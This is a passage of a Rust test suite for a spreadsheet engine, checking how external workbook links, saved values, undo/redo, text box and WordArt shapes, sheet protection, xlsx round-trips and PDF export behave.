    s.execute("formulas.defineName", json!({"name": "Zero", "refersTo": "=[0]Sheet1!$C$1"})).unwrap();
    assert_eq!(s.doc().unwrap().wb.names.iter().find(|n| n.name == "Zero").unwrap().formula, "Sheet1!$C$1");
    s.execute("cell.set", json!({"cell": "D4", "input": "=Zero"})).unwrap();
    s.execute("sheet.rename", json!({"sheet": 0, "name": "Data"})).unwrap();
    assert_eq!(v(&s, "D4"), Value::Number(7.0));
    // Pasted into a New Window of the same workbook, `[1]` is the same link.
    s.execute("edit.copy", json!({"range": "B1"})).unwrap();
    s.execute("view.newWindow", json!({})).unwrap();
    s.execute("edit.paste", json!({"at": "E1"})).unwrap();
    assert_eq!(s.execute("cell.get", json!({"cell": "E1"})).unwrap()["formula"], "=[1]S!$A$1");
    assert_eq!(v(&s, "E1"), Value::Number(5.0));
    // In another workbook it's kept only where that workbook holds the same link at that index;
    // otherwise `[1]` there would be a link it doesn't have (or a different workbook): `#REF!`.
    let other = gridcraft_model::ExternalBook {
        sheets: vec![gridcraft_model::ExternalSheet { name: "T".into(), ..Default::default() }],
        ..Default::default()
    };
    for (books, formula) in [(vec![], "=#REF!"), (vec![other], "=#REF!"), (vec![link], "=[1]S!$A$1")] {
        s.new_workbook();
        std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).external_books = books.into();
        s.execute("edit.paste", json!({"at": "E1"})).unwrap();
        assert_eq!(s.execute("cell.get", json!({"cell": "E1"})).unwrap()["formula"], formula);
    }
}

#[test]
fn kept_values_of_uncalculable_linked_names_move_with_their_cells() {
    // As read from a file: `[1]!Broken` is defined as #REF! in the link, and the cell shows the 20
    // Excel saved for it.
    let mut s = s();
    let names = vec![gridcraft_model::ExternalName { name: "Broken".into(), sheet: None, refers_to: "#REF!".into() }];
    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    wb.external_books = vec![gridcraft_model::ExternalBook { names, ..Default::default() }].into();
    let mut cell = gridcraft_model::Cell::formula(gridcraft_model::Formula::new("=[1]!Broken"));
    cell.value = Value::Number(20.0);
    wb.sheet_mut(0).unwrap().cells.set(CellRef::parse("H11").unwrap(), cell);
    wb.sheet_mut(0).unwrap().cells.set(CellRef::parse("G11").unwrap(), gridcraft_model::Cell::value(Value::Number(2.0)));
    wb.sheet_mut(0).unwrap().cells.set(CellRef::parse("G12").unwrap(), gridcraft_model::Cell::value(Value::Number(1.0)));
    // Moved by cut and paste.
    s.execute("edit.cut", json!({"range": "H11"})).unwrap();
    s.execute("edit.paste", json!({"at": "H15"})).unwrap();
    assert_eq!(v(&s, "H15"), Value::Number(20.0));
    // Moved by a sort, and by inserting rows above it.
    s.execute("edit.cut", json!({"range": "H15"})).unwrap();
    s.execute("edit.paste", json!({"at": "H11"})).unwrap();
    s.execute("data.sort", json!({"range": "G11:H12", "header": false, "keys": [{"column": "G"}]})).unwrap();
    assert_eq!(v(&s, "H12"), Value::Number(20.0));
    s.execute("home.insertRows", json!({"rows": "1:2"})).unwrap();
    assert_eq!(v(&s, "H14"), Value::Number(20.0));
}

#[test]
fn linked_dynamic_array_keeps_saved_spill_values_after_row_insert() {
    let mut s = s();
    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    wb.external_books = vec![gridcraft_model::ExternalBook {
        opaque: true,
        sheets: vec![gridcraft_model::ExternalSheet { name: "Data".into(), ..Default::default() }],
        ..Default::default()
    }]
    .into();
    let sh = wb.sheet_mut(0).unwrap();
    sh.cells.set(
        CellRef::parse("A5").unwrap(),
        gridcraft_model::Cell { value: Value::Number(10.0), ..gridcraft_model::Cell::formula(gridcraft_model::Formula::new("=[1]Data!A1:A2")) },
    );
    sh.spill_ranges.insert(CellRef::parse("A5").unwrap(), gridcraft_core::RangeRef::parse("A5:A6").unwrap());
    sh.spill.insert(CellRef::parse("A6").unwrap(), Value::Number(20.0));
    let d = s.doc_mut().unwrap();
    let mut wb = (*d.wb).clone();
    d.calc.recalc_all(&mut wb);
    d.wb = std::sync::Arc::new(wb);

    s.execute("home.insertRows", json!({"rows": "1:1"})).unwrap();
    assert_eq!((v(&s, "A6"), v(&s, "A7")), (Value::Number(10.0), Value::Number(20.0)));
}
#[test]
fn kept_values_of_uncalculable_linked_names_survive_edits_they_do_not_read() {
    // As read from a file: H11 `=[1]!Broken+G11`, where the link saved `Broken` as #REF!, shows
    // the 22 Excel saved for it.
    let mut s = s();
    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    let names = vec![gridcraft_model::ExternalName { name: "Broken".into(), sheet: None, refers_to: "#REF!".into() }];
    wb.external_books = vec![gridcraft_model::ExternalBook { names, ..Default::default() }].into();
    let mut cell = gridcraft_model::Cell::formula(gridcraft_model::Formula::new("=[1]!Broken+G11"));
    cell.value = Value::Number(22.0);
    wb.sheet_mut(0).unwrap().cells.set(CellRef::parse("H11").unwrap(), cell);
    wb.sheet_mut(0).unwrap().cells.set(CellRef::parse("G11").unwrap(), gridcraft_model::Cell::value(Value::Number(2.0)));
    // Edits that change nothing the formula reads keep its value.
    s.execute("cell.set", json!({"cell": "K5", "input": "1"})).unwrap();
    assert_eq!(v(&s, "H11"), Value::Number(22.0));
    s.execute("home.rowHeight", json!({"rows": "30:30", "height": 30})).unwrap();
    assert_eq!(v(&s, "H11"), Value::Number(22.0));
    s.execute("formulas.defineName", json!({"name": "Other", "refersTo": "=1"})).unwrap();
    assert_eq!(v(&s, "H11"), Value::Number(22.0));
    // Changing what it reads calculates it, with the uncalculable name as #REF!.
    s.execute("cell.set", json!({"cell": "G11", "input": "3"})).unwrap();
    assert_eq!(v(&s, "H11"), Value::Error(gridcraft_core::CellError::Ref));
}

#[test]
fn kept_values_give_way_when_a_table_resize_changes_what_they_read() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1:B3", "values": [["Name", "Qty"], ["a", 1], ["b", 2]]})).unwrap();
    s.execute("insert.table", json!({"range": "A1:B3", "header": true})).unwrap();
    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    wb.external_books = vec![gridcraft_model::ExternalBook {
        names: vec![gridcraft_model::ExternalName { name: "Broken".into(), sheet: None, refers_to: "#REF!".into() }],
        ..Default::default()
    }]
    .into();
    let mut linked = gridcraft_model::Cell::formula(gridcraft_model::Formula::new("=[1]!Broken+SUM(Table1[Qty])"));
    linked.value = Value::Number(99.0);
    wb.sheet_mut(0).unwrap().cells.set(CellRef::parse("D1").unwrap(), linked);
    let mut unrelated = gridcraft_model::Cell::formula(gridcraft_model::Formula::new("=[1]!Broken+A10"));
    unrelated.value = Value::Number(77.0);
    wb.sheet_mut(0).unwrap().cells.set(CellRef::parse("E1").unwrap(), unrelated);
    let d = s.doc_mut().unwrap();
    let mut wb = (*d.wb).clone();
    d.calc.recalc_all(&mut wb);
    d.wb = std::sync::Arc::new(wb);

    assert_eq!((v(&s, "D1"), v(&s, "E1")), (Value::Number(99.0), Value::Number(77.0)));
    s.execute("table.resize", json!({"table": "Table1", "range": "A1:B4"})).unwrap();
    assert_eq!(v(&s, "D1"), Value::Error(gridcraft_core::CellError::Ref));
    assert_eq!(v(&s, "E1"), Value::Number(77.0));
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!((v(&s, "D1"), v(&s, "E1")), (Value::Number(99.0), Value::Number(77.0)));
    s.execute("edit.redo", json!({})).unwrap();
    assert_eq!((v(&s, "D1"), v(&s, "E1")), (Value::Error(gridcraft_core::CellError::Ref), Value::Number(77.0)));
}

#[test]
fn kept_values_of_uncalculable_linked_names_give_way_when_a_structural_edit_changes_what_they_read() {
    // As read from a file, over a name the link saved as #REF!: H11 `=[1]!Broken+SUM(G10:G12)`
    // shows 22 and K11 `=[1]!Broken+J11` shows 7, as Excel saved them.
    let mut s = s();
    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    let names = vec![gridcraft_model::ExternalName { name: "Broken".into(), sheet: None, refers_to: "#REF!".into() }];
    wb.external_books = vec![gridcraft_model::ExternalBook { names, ..Default::default() }].into();
    for (at, text, saved) in [("H11", "=[1]!Broken+SUM(G10:G12)", 22.0), ("K11", "=[1]!Broken+J11", 7.0)] {
        let mut cell = gridcraft_model::Cell::formula(gridcraft_model::Formula::new(text));
        cell.value = Value::Number(saved);
        wb.sheet_mut(0).unwrap().cells.set(CellRef::parse(at).unwrap(), cell);
    }
    for (at, n) in [("G11", 2.0), ("J11", 1.0)] {
        wb.sheet_mut(0).unwrap().cells.set(CellRef::parse(at).unwrap(), gridcraft_model::Cell::value(Value::Number(n)));
    }
    // Moving the cells it reads changes nothing it reads: the values stay.
    s.execute("home.insertRows", json!({"rows": "1:1"})).unwrap();
    assert_eq!((v(&s, "H12"), v(&s, "K12")), (Value::Number(22.0), Value::Number(7.0)));
    // A deleted row inside its range, or a deleted cell it reads, calculates it again.
    s.execute("home.deleteRows", json!({"rows": "13:13"})).unwrap();
    assert_eq!((v(&s, "H12"), v(&s, "K12")), (Value::Error(gridcraft_core::CellError::Ref), Value::Number(7.0)));
    s.execute("home.deleteColumns", json!({"cols": "J:J"})).unwrap();
    assert_eq!(v(&s, "J12"), Value::Error(gridcraft_core::CellError::Ref));
}

/// A session as read from a file whose link saved the name `Broken` as #REF!: `cells` are
/// (cell, input, saved value of a formula), `names` (name, refers to).
fn kept_value_session(cells: &[(&str, &str, f64)], names: &[(&str, &str)]) -> Session {
    let mut s = s();
    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    let linked = vec![gridcraft_model::ExternalName { name: "Broken".into(), sheet: None, refers_to: "#REF!".into() }];
    wb.external_books = vec![gridcraft_model::ExternalBook { names: linked, ..Default::default() }].into();
    for (name, refers_to) in names {
        let formula = refers_to.to_string();
        wb.names.push(gridcraft_model::DefinedName {
            name: name.to_string(),
            scope: None,
            formula,
            comment: String::new(),
            hidden: false,
            uid: Default::default(),
            legacy_grid: false,
        });
    }
    for (at, input, saved) in cells {
        let cell = if let Some(f) = input.strip_prefix('=') {
            let mut cell = gridcraft_model::Cell::formula(gridcraft_model::Formula::new(f));
            cell.value = Value::Number(*saved);
            cell
        } else {
            gridcraft_model::Cell::value(Value::Number(input.parse().unwrap()))
        };
        wb.sheet_mut(0).unwrap().cells.set(CellRef::parse(at).unwrap(), cell);
    }
    // Calculated as on loading: the formulas over `Broken` keep their saved values.
    let d = s.doc_mut().unwrap();
    let mut wb = (*d.wb).clone();
    d.calc.recalc_all(&mut wb);
    d.wb = std::sync::Arc::new(wb);
    s
}

#[test]
fn kept_values_give_way_when_a_name_indirect_or_a_chain_through_a_name_reads_the_changed_cell() {
    let mut s = kept_value_session(
        &[
            ("A20", "5", 0.0),
            ("D22", "=[1]!Broken+X", 25.0),
            ("D23", "=[1]!Broken+INDIRECT(\"A20\")", 25.0),
            ("B26", "=X", 5.0),
            ("D26", "=[1]!Broken+B26", 25.0),
            ("D27", "=[1]!Broken+Y", 9.0),
        ],
        &[("X", "Sheet1!$A$20"), ("Y", "Sheet1!$A$40")],
    );
    s.execute("cell.set", json!({"cell": "A20", "input": "-1"})).unwrap();
    let r = Value::Error(gridcraft_core::CellError::Ref);
    assert_eq!([v(&s, "D22"), v(&s, "D23"), v(&s, "B26"), v(&s, "D26")], [r.clone(), r.clone(), Value::Number(-1.0), r]);
    // Y reads A40, which didn't change.
    assert_eq!(v(&s, "D27"), Value::Number(9.0));
}

#[test]
fn kept_values_over_indirect_give_way_on_a_structural_edit_as_on_any_edit() {
    // What INDIRECT reads isn't known before it runs: any edit calculates it, an inserted row too.
    let mut s = kept_value_session(&[("A20", "5", 0.0), ("D23", "=[1]!Broken+INDIRECT(\"A20\")", 25.0), ("D24", "=[1]!Broken+A20", 25.0)], &[]);
    s.execute("home.insertRows", json!({"rows": "1:1"})).unwrap();
    assert_eq!((v(&s, "D24"), v(&s, "D25")), (Value::Error(gridcraft_core::CellError::Ref), Value::Number(25.0)));
}

#[test]
fn kept_values_give_way_when_a_name_they_use_is_redefined() {
    let mut s =
        kept_value_session(&[("A20", "5", 0.0), ("D22", "=[1]!Broken+X", 25.0), ("D23", "=[1]!Broken+Y", 9.0)], &[("X", "Sheet1!$A$20"), ("Y", "7")]);
    s.execute("formulas.defineName", json!({"name": "X", "refersTo": "=7", "oldName": "X"})).unwrap();
    assert_eq!((v(&s, "D22"), v(&s, "D23")), (Value::Error(gridcraft_core::CellError::Ref), Value::Number(9.0)));
}

#[test]
fn kept_values_give_way_when_a_deleted_row_changes_a_formula_or_a_name_they_read() {
    let r = Value::Error(gridcraft_core::CellError::Ref);
    // A deleted row turns B25 `=A20` into `=#REF!`: D24 reads it. Then one turns `Z` into #REF!.
    let mut s = kept_value_session(
        &[
            ("A20", "5", 0.0),
            ("B25", "=A20", 5.0),
            ("D25", "=[1]!Broken+B25", 25.0),
            ("A50", "1", 0.0),
            ("D30", "=[1]!Broken+Z", 9.0),
            ("D31", "=[1]!Broken+B32", 4.0),
        ],
        &[("Z", "Sheet1!$A$50")],
    );
    s.execute("home.deleteRows", json!({"rows": "20:20"})).unwrap();
    assert_eq!(v(&s, "D24"), r.clone());
    // D30 (now D29) `=[1]!Broken+Z` reads A49 now: moved, not changed.
    assert_eq!(v(&s, "D29"), Value::Number(9.0));
    s.execute("home.deleteRows", json!({"rows": "49:49"})).unwrap();
    assert_eq!(v(&s, "D29"), r);
    // D30 `=[1]!Broken+B31` read nothing that changed.
    assert_eq!(v(&s, "D30"), Value::Number(4.0));
}
#[test]
fn evaluate_refuses_what_entry_refuses_and_says_why() {
    // `formulas.evaluate` (the CLI's `eval`, MCP's evaluate_formula) gave #NAME? for any formula
    // that didn't parse, which hid the cause: `=SUM(1;2)`, with the `;` a French or German Excel
    // uses, looked like an unknown function.
    let mut s = s();
    let eval = |s: &mut Session, f: &str| s.execute("formulas.evaluate", json!({"formula": f}));
    let e = eval(&mut s, "=SUM(1;2)").unwrap_err().to_string();
    assert!(e.contains("There's a problem with this formula") && e.contains("expected `,`"), "{e}");
    let e = eval(&mut s, "=DATEDIF(1,2)").unwrap_err().to_string();
    assert!(e.contains("too few arguments"), "{e}");
    // What entry accepts evaluates: an unknown function is #NAME?, as in Excel, missing closing
    // parentheses are added, and the `=` is optional.
    assert_eq!(eval(&mut s, "=SOMME(1,2)").unwrap(), json!({"error": "#NAME?"}));
    assert_eq!(eval(&mut s, "=SUM(1,2").unwrap(), json!(3.0));
    assert_eq!(eval(&mut s, "1/4").unwrap(), json!(0.25));
}

#[test]
fn an_incomplete_formula_is_refused_with_an_error_about_what_was_typed() {
    // #2030: `=1+` said "unexpected `)`", although no `)` was typed: entry closes missing
    // parentheses and reported the error of its last retry.
    let mut s = s();
    for (input, msg) in [("=1+", "unexpected end of formula"), ("=SUM(1,+", "unexpected end of formula")] {
        let e = s.execute("cell.set", json!({"cell": "A1", "input": input})).unwrap_err().to_string();
        assert!(e.contains("problem with this formula") && e.contains(msg), "{input}: {e}");
        assert!(!e.contains('`'), "{input}: {e}");
    }
    // Missing closing parentheses are still added.
    s.execute("cell.set", json!({"cell": "A1", "input": "=SUM(1,(2+3"})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Number(6.0));
}

#[test]
fn undo_redo() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "1"})).unwrap();
    s.execute("cell.set", json!({"cell": "A1", "input": "2"})).unwrap();
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Number(1.0));
    s.execute("edit.redo", json!({})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Number(2.0));
    assert!(s.doc().unwrap().is_dirty());
}

#[test]
fn redo_selects_the_redone_cell() {
    // #1855: type into A1..A3, click A1, undo, redo: the selection follows the edit to A3.
    let mut s = s();
    for (cell, text) in [("A1", "first"), ("A2", "second"), ("A3", "third")] {
        s.execute("selection.set", json!({"cell": cell})).unwrap();
        s.execute("cell.set", json!({"cell": cell, "input": text})).unwrap();
    }
    s.execute("selection.set", json!({"cell": "A1"})).unwrap();
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(s.doc().unwrap().selection.a1(), "A3");
    s.execute("edit.redo", json!({})).unwrap();
    assert_eq!(v(&s, "A3"), Value::from("third"));
    assert_eq!(s.doc().unwrap().selection.a1(), "A3");
}

#[test]
fn bulk_formula_history_is_bounded_and_latest_edit_still_undoes() {
    use std::sync::Arc;

    use gridcraft_model::{Cell, Formula, Workbook};

    let mut current = Arc::new(Workbook::new());
    let mut history = Vec::new();
    let budget = 64 * 1024;
    for version in 0..5 {
        let previous = current.clone();
        let mut next = (*previous).clone();
        let sheet = next.sheet_mut(0).unwrap();
        for row in 0..128 {
            sheet.cells.set(CellRef::new(row, 0), Cell::formula(Formula::new(&format!("=B{}+{}", row + 1, version))));
        }
        current = Arc::new(next);
        crate::push_history_with_budget(&mut history, format!("edit {version}"), previous, &current, crate::Selection::default(), budget);
    }
    assert!(history.len() < 5, "bulk edits should evict old steps before reaching the count limit");
    assert_eq!(history.last().unwrap().label, "edit 4");
    assert!(history.len() == 1 || history.iter().map(|e| e.retained_bytes).sum::<usize>() <= budget);

    let mut session = s();
    let doc = session.doc_mut().unwrap();
    doc.wb = current;
    doc.undo = history;
    session.execute("edit.undo", json!({})).unwrap();
    assert_eq!(session.doc().unwrap().wb.active().unwrap().cells.get(CellRef::new(0, 0)).unwrap().formula.as_ref().unwrap().text(), "B1+3");
    session.execute("edit.redo", json!({})).unwrap();
    assert_eq!(session.doc().unwrap().wb.active().unwrap().cells.get(CellRef::new(0, 0)).unwrap().formula.as_ref().unwrap().text(), "B1+4");
}

#[test]
fn small_edits_keep_the_full_undo_depth() {
    let mut session = s();
    for number in 0..100 {
        session.execute("cell.set", json!({"cell": "A1", "input": number.to_string()})).unwrap();
    }
    assert_eq!(session.doc().unwrap().undo.len(), 100);
    session.execute("edit.undo", json!({"steps": 100})).unwrap();
    assert_eq!(v(&session, "A1"), Value::Empty);
}

#[test]
fn shape_text_edit_undo_redo_and_noop() {
    let mut s = s();
    let id = s.execute("insert.textBox", json!({"at": "C4", "width": 210, "height": 90, "text": "Original"})).unwrap()["shape"].clone();
    let original = s.doc().unwrap().wb.active().unwrap().shapes[0].clone();
    let mut changed = original.clone();
    changed.text = "First line\n\nSecond line & <text>".into();
    let undo_len = s.doc().unwrap().undo.len();
    s.execute("shape.setText", json!({"id": id, "text": changed.text})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes[0], changed);
    assert_eq!(s.doc().unwrap().undo.len(), undo_len + 1);
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes[0], original);

    let before_noop = s.doc().unwrap().wb.clone();
    let revision = s.doc().unwrap().revision;
    s.execute("shape.setText", json!({"id": id, "text": "Original"})).unwrap();
    assert!(std::sync::Arc::ptr_eq(&s.doc().unwrap().wb, &before_noop));
    assert_eq!(s.doc().unwrap().revision, revision);
    assert_eq!(s.doc().unwrap().undo.len(), undo_len);
    assert_eq!(s.doc().unwrap().redo.len(), 1);
    s.execute("edit.redo", json!({})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes[0], changed);

    s.execute("shape.setText", json!({"id": id, "text": ""})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes[0].text, "");
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes[0], changed);
}

#[test]
fn shape_text_rejects_invalid_targets_and_params() {
    let mut s = s();
    let id = s.execute("insert.textBox", json!({"text": "Original"})).unwrap()["shape"].clone();
    let rectangle = s.execute("insert.shape", json!({"kind": "rectangle", "text": "Rectangle"})).unwrap()["shape"].clone();
    let before = s.doc().unwrap().wb.clone();
    let undo_len = s.doc().unwrap().undo.len();
    for params in [
        json!({}),
        json!({"id": id}),
        json!({"id": id, "text": 12}),
        json!({"id": "1", "text": "bad id"}),
        json!({"id": -1, "text": "bad id"}),
        json!({"id": 1.5, "text": "bad id"}),
        json!({"id": u64::from(u32::MAX) + 1, "text": "bad id"}),
        json!({"id": 999, "text": "unknown"}),
        json!({"id": rectangle, "text": "not a text box"}),
    ] {
        assert!(matches!(s.execute("shape.setText", params), Err(crate::EngineError::BadParams { .. })));
        assert!(std::sync::Arc::ptr_eq(&s.doc().unwrap().wb, &before));
        assert_eq!(s.doc().unwrap().undo.len(), undo_len);
    }
    s.execute("home.insertSheet", json!({})).unwrap();
    assert!(matches!(s.execute("shape.setText", json!({"id": id, "text": "wrong sheet"})), Err(crate::EngineError::BadParams { .. })));
    assert_eq!(s.doc().unwrap().wb.sheet(0).unwrap().shapes[0].text, "Original");
    assert!(s.doc().unwrap().wb.active().unwrap().shapes.is_empty());
}

#[test]
fn shape_text_respects_sheet_protection() {
    let mut s = s();
    let id = s.execute("insert.textBox", json!({"text": "Original"})).unwrap()["shape"].clone();
    s.execute("review.protectSheet", json!({})).unwrap();
    let before = s.doc().unwrap().wb.clone();
    let undo_len = s.doc().unwrap().undo.len();
    assert!(s.execute("shape.setText", json!({"id": id, "text": "Changed"})).is_err());
    assert!(std::sync::Arc::ptr_eq(&s.doc().unwrap().wb, &before));
    assert_eq!(s.doc().unwrap().undo.len(), undo_len);
    s.execute("review.unprotectSheet", json!({})).unwrap();
    s.execute("shape.setText", json!({"id": id, "text": "Changed"})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes[0].text, "Changed");
}

#[test]
fn shape_text_is_capped_like_a_cell() {
    let mut s = s();
    let id = s.execute("insert.textBox", json!({"text": "Original"})).unwrap()["shape"].clone();
    // The cap counts characters, not bytes.
    let longest = "é".repeat(32_767);
    s.execute("shape.setText", json!({"id": id, "text": longest})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes[0].text.chars().count(), 32_767);
    let undo_len = s.doc().unwrap().undo.len();
    let too_long = "x".repeat(32_768);
    assert!(matches!(s.execute("shape.setText", json!({"id": id, "text": too_long})), Err(crate::EngineError::BadParams { .. })));
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes[0].text.chars().count(), 32_767);
    assert_eq!(s.doc().unwrap().undo.len(), undo_len);
}

#[test]
fn shape_text_edit_survives_xlsx_roundtrip() {
    let mut s = s();
    s.execute("insert.textBox", json!({"text": "Imported"})).unwrap();
    let saved = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    s.execute("file.open", json!({"name": "text-box.xlsx", "base64": saved["base64"]})).unwrap();
    let id = s.doc().unwrap().wb.active().unwrap().shapes[0].id;
    let text = "Edited & <escaped>\n\nLast line\n";
    s.execute("shape.setText", json!({"id": id, "text": text})).unwrap();
    let saved = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    s.execute("file.open", json!({"name": "edited.xlsx", "base64": saved["base64"]})).unwrap();
    let shape = &s.doc().unwrap().wb.active().unwrap().shapes[0];
    assert_eq!(shape.kind, gridcraft_model::ShapeKind::TextBox);
    assert_eq!(shape.text, text);
}

#[test]
fn word_art_insert_respects_sheet_protection() {
    let mut s = s();
    s.execute("review.protectSheet", json!({})).unwrap();
    let before = s.doc().unwrap().wb.clone();
    let undo_len = s.doc().unwrap().undo.len();
    assert!(s.execute("insert.wordArt", json!({})).is_err());
    assert!(std::sync::Arc::ptr_eq(&s.doc().unwrap().wb, &before));
    assert_eq!(s.doc().unwrap().undo.len(), undo_len);
    s.execute("review.unprotectSheet", json!({})).unwrap();
    s.execute("insert.wordArt", json!({})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes.len(), 1);
}

#[test]
fn word_art_inserts_with_defaults_and_undoes() {
    use gridcraft_model::ShapeKind;
    let mut s = s();
    // Empty params: default style and text, no dialog.
    let r = s.execute("insert.wordArt", json!({})).unwrap();
    assert!(s.take_ui_requests().is_empty());
    let shape = s.doc().unwrap().wb.active().unwrap().shapes[0].clone();
    assert_eq!(shape.id, r["shape"].as_u64().unwrap() as u32);
    assert_eq!(shape.kind, ShapeKind::WordArt);
    assert_eq!(shape.text, crate::cmd::wordart::DEFAULT_TEXT);
    assert!(shape.anchor.width > 8.0 && shape.format.text_color.is_some());
    // Named style plus overrides; restyle and edit the text through wordArt.set.
    s.execute("insert.wordArt", json!({"style": "ember", "text": "Q3", "fontSize": 60, "shadow": false, "outline": "#112233", "outlineWidth": 3}))
        .unwrap();
    let ember = s.doc().unwrap().wb.active().unwrap().shapes[1].clone();
    assert_eq!(ember.format.font_size, Some(60.0));
    assert_eq!((ember.format.text_shadow, ember.format.text_outline.map(|o| o.1)), (None, Some(3.0)));
    s.execute("wordArt.set", json!({"id": ember.id, "style": 3, "text": "Q4"})).unwrap();
    let styled = s.doc().unwrap().wb.active().unwrap().shapes[1].clone();
    assert_eq!((styled.text.as_str(), styled.format.italic), ("Q4", true));
    s.execute("shape.setText", json!({"id": ember.id, "text": "Q5"})).unwrap();
    s.execute("edit.undo", json!({})).unwrap();
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes[1], ember);
    s.execute("edit.redo", json!({})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes[1].text, "Q4");
    // Moves and deletes like any floating shape.
    s.execute("object.move", json!({"kind": "shape", "id": ember.id, "at": "D4"})).unwrap();
    s.execute("object.delete", json!({"kind": "shape", "id": ember.id})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes.len(), 1);
}

#[test]
fn word_art_rejects_hostile_params() {
    let mut s = s();
    let id = s.execute("insert.wordArt", json!({})).unwrap()["shape"].clone();
    let rectangle = s.execute("insert.shape", json!({"kind": "rectangle"})).unwrap()["shape"].clone();
    let before = s.doc().unwrap().wb.clone();
    for (cmd, params) in [
        ("insert.wordArt", json!({"style": "No Such Style"})),
        ("insert.wordArt", json!({"style": 99})),
        ("insert.wordArt", json!({"style": -1})),
        ("insert.wordArt", json!({"text": 5})),
        ("insert.wordArt", json!({"text": ""})),
        ("insert.wordArt", json!({"text": "x".repeat(crate::cmd::wordart::MAX_CHARS + 1)})),
        ("insert.wordArt", json!({"fill": "not a colour"})),
        ("wordArt.set", json!({})),
        ("wordArt.set", json!({"id": 999})),
        ("wordArt.set", json!({"id": rectangle})),
        ("shape.setText", json!({"id": id, "text": ""})),
    ] {
        assert!(matches!(s.execute(cmd, params), Err(crate::EngineError::BadParams { .. })), "{cmd}");
        assert!(std::sync::Arc::ptr_eq(&s.doc().unwrap().wb, &before));
    }
    // Absurd sizes are clamped, not trusted.
    s.execute("insert.wordArt", json!({"fontSize": 1e12, "width": 1e300, "height": -5})).unwrap();
    let big = &s.doc().unwrap().wb.active().unwrap().shapes[2];
    assert!(big.anchor.width <= 4000.0 && big.anchor.height >= 8.0 && big.format.font_size == Some(400.0));
}

#[test]
fn word_art_survives_xlsx_roundtrip() {
    use gridcraft_model::ShapeKind;
    let mut s = s();
    s.execute("insert.wordArt", json!({"style": "Lagoon", "text": "Sales <2026>\nOutlook & more"})).unwrap();
    let before = s.doc().unwrap().wb.active().unwrap().shapes[0].clone();
    let saved = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    s.execute("file.open", json!({"name": "wordart.xlsx", "base64": saved["base64"]})).unwrap();
    let after = &s.doc().unwrap().wb.active().unwrap().shapes[0];
    assert_eq!(after.kind, ShapeKind::WordArt);
    assert_eq!(after.text, before.text);
    assert_eq!(after.format.text_color, before.format.text_color);
    assert_eq!(after.format.text_outline, before.format.text_outline);
    assert_eq!(after.format.text_shadow, before.format.text_shadow);
    assert_eq!((after.format.bold, after.format.italic, after.format.font_size), (true, true, before.format.font_size));
    assert!(after.format.no_line);
}

/// White text with a green outline (Mint Outline) prints its outline, so it is not invisible on a
/// white page.
#[test]
fn word_art_outline_prints() {
    let mut s = s();
    s.execute("insert.wordArt", json!({"style": "Mint Outline", "text": "VISIBLE", "at": "A1"})).unwrap();
    let pdf = s.execute("file.exportPdf", json!({"range": "A1:G10"})).unwrap();
    let data = crate::io::base64_decode(pdf["base64"].as_str().unwrap()).unwrap();
    let text = String::from_utf8_lossy(&data);
    let outline = text.matches("0.18 0.608 0.416 rg").count();
    assert!(outline >= 1, "the outline colour (2E9B6A) is drawn");
    assert_eq!(text.matches("(VISIBLE) Tj").count(), 9, "eight outline copies under the white text");
    assert!(text.contains("1 1 1 rg"), "the white fill is drawn on top");
    // The last copy drawn is the filled text, in white; every outline copy comes before it.
    let before_fill = &text[..text.rfind("(VISIBLE) Tj").unwrap()];
    assert!(before_fill.rfind("1 1 1 rg") > before_fill.rfind("0.18 0.608 0.416 rg"), "the white fill is drawn last");
    assert_eq!(before_fill.matches("(VISIBLE) Tj").count(), 8);
}

#[test]
fn no_border_clears_only_shared_edges_and_undo_restores_them() {
    use gridcraft_core::RangeRef;
    use gridcraft_model::{BorderLine, Borders};

    for (range, neighbors) in [
        ("B2", &[("B1", "bottom"), ("B3", "top"), ("A2", "right"), ("C2", "left")][..]),
        (
            "B2:C3",
            &[("B1", "bottom"), ("C1", "bottom"), ("B4", "top"), ("C4", "top"), ("A2", "right"), ("A3", "right"), ("D2", "left"), ("D3", "left")][..],
        ),
    ] {
        let mut s = s();
        s.execute("range.setValues", json!({"range": "A1", "values": [[1, 2, 3, 4], [5, 6, 7, 8], [9, 10, 11, 12], [13, 14, 15, 16]]})).unwrap();
        s.execute("cell.set", json!({"cell": "D4", "input": "=SUM(A1:C1)"})).unwrap();
        s.execute("home.bold", json!({"range": "A1:D4", "on": true})).unwrap();
        for preset in ["all", "diagonalDown"] {
            s.execute("home.borders", json!({"range": "A1:D4", "preset": preset, "style": "double", "color": "#CC3344"})).unwrap();
        }
